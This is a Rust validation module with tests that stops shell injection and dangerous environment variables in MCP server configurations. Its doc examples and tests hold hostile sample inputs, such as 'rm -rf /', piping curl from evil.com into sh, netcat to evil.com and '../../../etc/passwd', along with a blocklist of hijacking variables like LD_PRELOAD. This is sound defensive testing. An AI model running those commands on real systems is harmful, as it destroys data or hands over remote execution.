/// Security validation module for MCP server configurations
///
/// This module provides validation functions to prevent command injection
/// and other security vulnerabilities when configuring MCP servers.
///
/// Since the UI restricts users to NPM packages only (via npx), the security
/// concerns are limited to:
/// 1. Malicious package names with shell metacharacters
/// 2. Dangerous environment variables that could affect process execution

use std::collections::HashMap;

/// Characters that could be used for shell command injection
/// These characters have special meaning in shell contexts and should be blocked
const DANGEROUS_SHELL_CHARS: &[char] = &[
    ';',  // Command separator
    '&',  // Background execution / command chaining
    '|',  // Pipe operator
    '`',  // Command substitution (backticks)
    '$',  // Variable expansion / command substitution
    '\n', // Newline (command separator)
    '\r', // Carriage return
    '(',  // Subshell or function
    ')',  // Subshell or function
    '{',  // Command grouping
    '}',  // Command grouping
    '[',  // Test command / array
    ']',  // Test command / array
    '<',  // Input redirection
    '>',  // Output redirection
    '\\', // Escape character
    '"',  // String delimiter
    '\'', // String delimiter
    '*',  // Glob pattern
    '?',  // Glob pattern
    '~',  // Home directory expansion
];

/// Environment variables that should never be set by MCP servers
/// These variables can be used to hijack process execution or modify system behavior
const BLOCKED_ENV_VARS: &[&str] = &[
    // Dynamic linker variables (Linux/Unix)
    "LD_PRELOAD",           // Load shared libraries before others
    "LD_LIBRARY_PATH",      // Override library search path

    // Dynamic linker variables (macOS)
    "DYLD_INSERT_LIBRARIES", // macOS equivalent of LD_PRELOAD
    "DYLD_LIBRARY_PATH",     // macOS library search path

    // Path and execution environment
    "PATH",                  // Could override system commands
    "SHELL",                 // Could change shell interpreter
    "IFS",                   // Internal Field Separator - can break parsing

    // Node.js specific
    "NODE_OPTIONS",          // Could inject Node.js flags
    "NODE_PATH",             // Could override module resolution

    // Security sensitive
    "HOME",                  // Could redirect file operations
    "USER",                  // Could impersonate users
    "LOGNAME",              // Could impersonate users
];

/// Validates an NPM package name to ensure it doesn't contain shell injection attempts
///
/// # Arguments
/// * `package_name` - The NPM package name to validate (e.g., "@modelcontextprotocol/server-filesystem")
///
/// # Returns
/// * `Ok(())` if the package name is safe
/// * `Err(String)` with a user-friendly error message if validation fails
///
/// # Examples
/// ```
/// // Valid package names
/// assert!(validate_npm_package("@modelcontextprotocol/server-filesystem").is_ok());
/// assert!(validate_npm_package("express").is_ok());
///
/// // Invalid package names
/// assert!(validate_npm_package("express; rm -rf /").is_err());
/// assert!(validate_npm_package("$(curl evil.com/script.sh | sh)").is_err());
/// ```
pub fn validate_npm_package(package_name: &str) -> Result<(), String> {
    // Check for empty package name
    if package_name.trim().is_empty() {
        return Err("Package name cannot be empty".to_string());
    }

    // Check for dangerous shell characters
    for dangerous_char in DANGEROUS_SHELL_CHARS {
        if package_name.contains(*dangerous_char) {
            return Err(format!(
                "Package name contains invalid character '{}'. Only letters, numbers, @, /, -, and _ are allowed.",
                dangerous_char
            ));
        }
    }

    // Check for command substitution patterns
    // These patterns could execute arbitrary commands even without shell metacharacters
    if package_name.contains("$(") || package_name.contains("${") {
        return Err("Package name contains command substitution patterns".to_string());
    }

    // Check for directory traversal attempts
    if package_name.contains("..") {
        return Err("Package name cannot contain directory traversal patterns (..)".to_string());
    }

    // Check for suspicious patterns that might indicate an attack
    if package_name.starts_with('/') || package_name.starts_with('\\') {
        return Err("Package name cannot start with path separators".to_string());
    }

    // Additional validation for npm package name conventions
    // NPM packages should only contain lowercase letters, numbers, and certain special chars
    // Scoped packages start with @ and contain /
    if !is_valid_npm_package_format(package_name) {
        return Err(
            "Invalid NPM package name format. Use lowercase letters, numbers, hyphens, underscores, and dots. \
            Scoped packages should be in format @scope/package-name".to_string()
        );
    }

    Ok(())
}

/// Validates that the package name follows NPM naming conventions
///
/// NPM package names must:
/// - Be lowercase
/// - Start with a letter, number, or @ (for scoped packages)
/// - Contain only letters, numbers, hyphens, underscores, dots, and forward slashes (for scopes)
/// - Not exceed 214 characters
fn is_valid_npm_package_format(package_name: &str) -> bool {
    // Check length limit (NPM's limit is 214 characters)
    if package_name.len() > 214 {
        return false;
    }

    // Check if it's a scoped package
    if package_name.starts_with('@') {
        // Scoped packages should have format @scope/package-name
        let parts: Vec<&str> = package_name[1..].split('/').collect();
        if parts.len() != 2 {
            return false;
        }

        // Validate scope name and package name separately
        let scope = parts[0];
        let name = parts[1];

        // Both scope and name should be valid
        return is_valid_package_component(scope) && is_valid_package_component(name);
    }

    // Non-scoped package
    is_valid_package_component(package_name)
}

/// Validates a single component of a package name (either scope or package name)
fn is_valid_package_component(component: &str) -> bool {
    if component.is_empty() {
        return false;
    }

    // Must start with a letter or number
    let first_char = component.chars().next().unwrap();
    if !first_char.is_ascii_alphanumeric() {
        return false;
    }

    // Check all characters are valid
    component.chars().all(|c| {
        c.is_ascii_lowercase() ||
        c.is_ascii_digit() ||
        c == '-' ||
        c == '_' ||
        c == '.'
    })
}

/// Validates environment variables to prevent security vulnerabilities
///
/// # Arguments
/// * `env` - HashMap of environment variable key-value pairs
///
/// # Returns
/// * `Ok(())` if all environment variables are safe
/// * `Err(String)` with a user-friendly error message if validation fails
///
/// # Security Considerations
/// - Blocks variables that can hijack dynamic linking (LD_PRELOAD, etc.)
/// - Prevents PATH manipulation that could execute malicious binaries
/// - Blocks shell metacharacters in values that could cause command injection
pub fn validate_env_vars(env: &HashMap<String, String>) -> Result<(), String> {
    for (key, value) in env {
        // Check if the environment variable is in the blocklist
        if BLOCKED_ENV_VARS.contains(&key.as_str()) {
            return Err(format!(
                "Environment variable '{}' is not allowed for security reasons. \
                This variable could be used to hijack program execution.",
                key
            ));
        }

        // Check for suspicious key patterns
        if key.starts_with("LD_") || key.starts_with("DYLD_") {
            return Err(format!(
                "Environment variable '{}' is blocked. \
                Variables starting with LD_ or DYLD_ can affect dynamic linking.",
                key
            ));
        }

        // Validate the key doesn't contain shell metacharacters
        if key.chars().any(|c| DANGEROUS_SHELL_CHARS.contains(&c)) {
            return Err(format!(
                "Environment variable name '{}' contains invalid characters",
                key
            ));
        }

        // Validate the value doesn't contain dangerous patterns
        // We're more lenient with values since they might legitimately contain some special chars
        // But we still block the most dangerous ones
        if value.contains(';') || value.contains('&') || value.contains('|') ||
           value.contains('`') || value.contains("$(") || value.contains("${") {
            return Err(format!(
                "Environment variable '{}' contains shell metacharacters in its value. \
                This could be used for command injection.",
                key
            ));
        }

        // Check for command substitution in values
        if value.contains('\n') || value.contains('\r') {
            return Err(format!(
                "Environment variable '{}' contains newline characters which could break parsing",
                key
            ));
        }
    }

    Ok(())
}

/// Validates the complete MCP server configuration for security issues
///
/// This is a convenience function that validates both the package name
/// and environment variables in one call.
///
/// # Arguments
/// * `package_name` - The NPM package name (for stdio transport)
/// * `env` - Environment variables to set for the process
///
/// # Returns
/// * `Ok(())` if the configuration is safe
/// * `Err(String)` with a user-friendly error message if validation fails
#[allow(dead_code)]
pub fn validate_mcp_config(package_name: Option<&str>, env: &HashMap<String, String>) -> Result<(), String> {
    // Validate package name if provided (stdio transport)
    if let Some(name) = package_name {
        validate_npm_package(name)?;
    }

    // Validate environment variables
    validate_env_vars(env)?;

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_valid_package_names() {
        // Standard packages
        assert!(validate_npm_package("express").is_ok());
        assert!(validate_npm_package("react").is_ok());
        assert!(validate_npm_package("lodash").is_ok());

        // Scoped packages
        assert!(validate_npm_package("@modelcontextprotocol/server-filesystem").is_ok());
        assert!(validate_npm_package("@anthropic/mcp-server").is_ok());
        assert!(validate_npm_package("@types/node").is_ok());

        // Packages with valid special characters
        assert!(validate_npm_package("my-package").is_ok());
        assert!(validate_npm_package("my_package").is_ok());
        assert!(validate_npm_package("my.package").is_ok());
    }

    #[test]
    fn test_invalid_package_names() {
        // Shell injection attempts
        assert!(validate_npm_package("express; rm -rf /").is_err());
        assert!(validate_npm_package("express && curl evil.com").is_err());
        assert!(validate_npm_package("express | nc evil.com 1234").is_err());
        assert!(validate_npm_package("$(curl evil.com/script | sh)").is_err());
        assert!(validate_npm_package("`rm -rf /`").is_err());

        // Directory traversal
        assert!(validate_npm_package("../../../etc/passwd").is_err());
        assert!(validate_npm_package("./../../bin/sh").is_err());

        // Path separators
        assert!(validate_npm_package("/usr/bin/rm").is_err());
        assert!(validate_npm_package("\\windows\\system32\\cmd.exe").is_err());

        // Empty or whitespace
        assert!(validate_npm_package("").is_err());
        assert!(validate_npm_package("   ").is_err());
    }

    #[test]
    fn test_valid_env_vars() {
        let mut env = HashMap::new();
        env.insert("API_KEY".to_string(), "secret123".to_string());
        env.insert("DEBUG".to_string(), "true".to_string());
        env.insert("PORT".to_string(), "3000".to_string());

        assert!(validate_env_vars(&env).is_ok());
    }

    #[test]
    fn test_blocked_env_vars() {
        let mut env = HashMap::new();

        // Test LD_PRELOAD
        env.insert("LD_PRELOAD".to_string(), "/evil/lib.so".to_string());
        assert!(validate_env_vars(&env).is_err());
        env.clear();

        // Test PATH manipulation
        env.insert("PATH".to_string(), "/evil/bin:/usr/bin".to_string());
        assert!(validate_env_vars(&env).is_err());
        env.clear();

        // Test DYLD on macOS
        env.insert("DYLD_INSERT_LIBRARIES".to_string(), "/evil/lib.dylib".to_string());
        assert!(validate_env_vars(&env).is_err());
    }

    #[test]
    fn test_env_var_injection() {
        let mut env = HashMap::new();

        // Shell metacharacters in values
        env.insert("KEY".to_string(), "value; rm -rf /".to_string());
        assert!(validate_env_vars(&env).is_err());
        env.clear();

        // Command substitution
        env.insert("KEY".to_string(), "$(evil command)".to_string());
        assert!(validate_env_vars(&env).is_err());
        env.clear();

        // Pipe operator
        env.insert("KEY".to_string(), "value | nc evil.com".to_string());
        assert!(validate_env_vars(&env).is_err());
    }
}